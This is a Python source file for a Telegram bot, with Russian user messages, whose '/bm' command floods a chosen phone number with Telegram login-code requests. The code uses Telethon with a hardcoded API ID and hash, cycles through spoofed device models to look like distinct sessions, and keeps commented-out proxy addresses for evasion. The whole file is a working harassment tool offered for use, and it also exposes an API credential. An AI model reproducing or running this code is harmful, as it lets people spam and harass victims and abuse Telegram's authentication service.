import telebot
import asyncio
import random
import time
from telethon import TelegramClient
from telethon.tl.functions.auth import SendCodeRequest
from telethon.tl.types import SendMessageTypingAction
import os
import json

SESSIONS_DIR = "sessions"
os.makedirs(SESSIONS_DIR, exist_ok=True)

API_ID = 26492958
API_HASH = '7f5941da73adf6125e8e27bce4338850'


SESSIONS = [
    {"device_model": "Samsung Galaxy S21", "system_version": "Android 12", "app_version": "8.4.1"},
    {"device_model": "Samsung Galaxy S13", "system_version": "Android 10", "app_version": "3.2.1"},
    {"device_model": "iPhone 13 Pro", "system_version": "iOS 15.4", "app_version": "8.4.1"},
    {"device_model": "Xiaomi Mi 11", "system_version": "Android 11", "app_version": "8.4.1"},
    {"device_model": "Huawei P40", "system_version": "Android 10", "app_version": "8.4.1"},
    {"device_model": "Google Pixel 6", "system_version": "Android 12", "app_version": "8.4.1"},
    {"device_model": "iPad Pro", "system_version": "iOS 15", "app_version": "8.4.1"},
    {"device_model": "OnePlus 9", "system_version": "Android 11", "app_version": "8.4.1"},
    {"device_model": "Windows Desktop", "system_version": "Windows 10", "app_version": "2.8.1"},
    
    {"device_model": "Xiaomi RI 9", "system_version": "Android 8", "app_version": "2.1.1"},
    {"device_model": "Huawei PSmart+", "system_version": "Android 12", "app_version": "8.9.1"},
    {"device_model": "Google Note 8", "system_version": "Android 12", "app_version": "3.7.2"},
    {"device_model": "iPad Pro", "system_version": "iOS 10", "app_version": "7.4.1"},
    {"device_model": "OnePlus 3", "system_version": "Android 11", "app_version": "9.4.1"},
    
    {"device_model": "Mac Desktop", "system_version": "macOS 12", "app_version": "8.4.1"},
    {"device_model": "Linux Desktop", "system_version": "Ubuntu 20.04", "app_version": "8.4.1"},
]

async def send_code_request(phone, session_info):
    try:

        session_name = f"{session_info['device_model'].replace(' ', '_')}_{random.randint(1000, 9999)}"
        session_path = os.path.join(SESSIONS_DIR, session_name)
        
        #proxies = [
         #   ("http", '158.160.168.167', 3128),
          #  ("http", '85.30.219.207', 8080),
           # ("http", '95.140.17.150', 3128),
            #("http", '188.124.230.43', 19445)
             #    ]
        #proxy = random.choice(proxies)
        #print(proxy)
        
        client = TelegramClient(
            session=session_path,
            api_id=API_ID,
            api_hash=API_HASH,
            device_model=session_info['device_model'],
            system_version=session_info['system_version'],
            app_version=session_info['app_version']
            #proxy=proxy,
            #timeout=10000,
            #request_retries=0,
            #connection_retries=0
        )
        
        await client.connect()
        

        result = await client.send_code_request(phone)
        

        await asyncio.sleep(random.uniform(1, 3))
        
        await client.disconnect()
        

        if os.path.exists(session_path + ".session"):
            os.remove(session_path + ".session")
            
        return True
    except Exception as e:
        print(f"Ошибка при отправке кода: {e}")
        return False

def start_bombing(bot, phone, count):
    successful_attempts = 0
    
    for i in range(count):

        session_info = random.choice(SESSIONS)
        
        try:
            result = asyncio.run(send_code_request(phone, session_info))
            if result:
                successful_attempts += 1
                time.sleep(3)
                print(f"Успешная попытка #{successful_attempts} с устройства {session_info['device_model']}")
        except Exception as e:
            print(f"Ошибка в потоке: {e}")
    
    return successful_attempts



def handle_bomb(bot, message):
    try:
        args = message.text.split()
        if len(args) < 3:
            bot.send_message(message.chat.id, 'Использование: /bm +7XXXXXXXXXX количество_попыток')
            return
        
        phone = args[1]
        try:
            count = int(args[2])
        except ValueError:
            bot.send_message(message.chat.id, 'Количество попыток должно быть числом')
            return
        
        if count > 20:
            bot.send_message(message.chat.id, 'Максимальное количество попыток - 20')
            return

        bot.send_message(message.chat.id, f'Процесс..')
        
        import threading
        thread = threading.Thread(target=run_bombing, args=(bot, phone, count, message.chat.id))
        thread.start()
        
    except Exception as e:
        bot.send_message(message.chat.id, f' Ошибка: {str(e)}')

def run_bombing(bot, phone, count, chat_id):
    successful = start_bombing(bot, phone, count)
    bot.send_message(chat_id, f' Готово! Успешных попыток: {successful}/{count}')



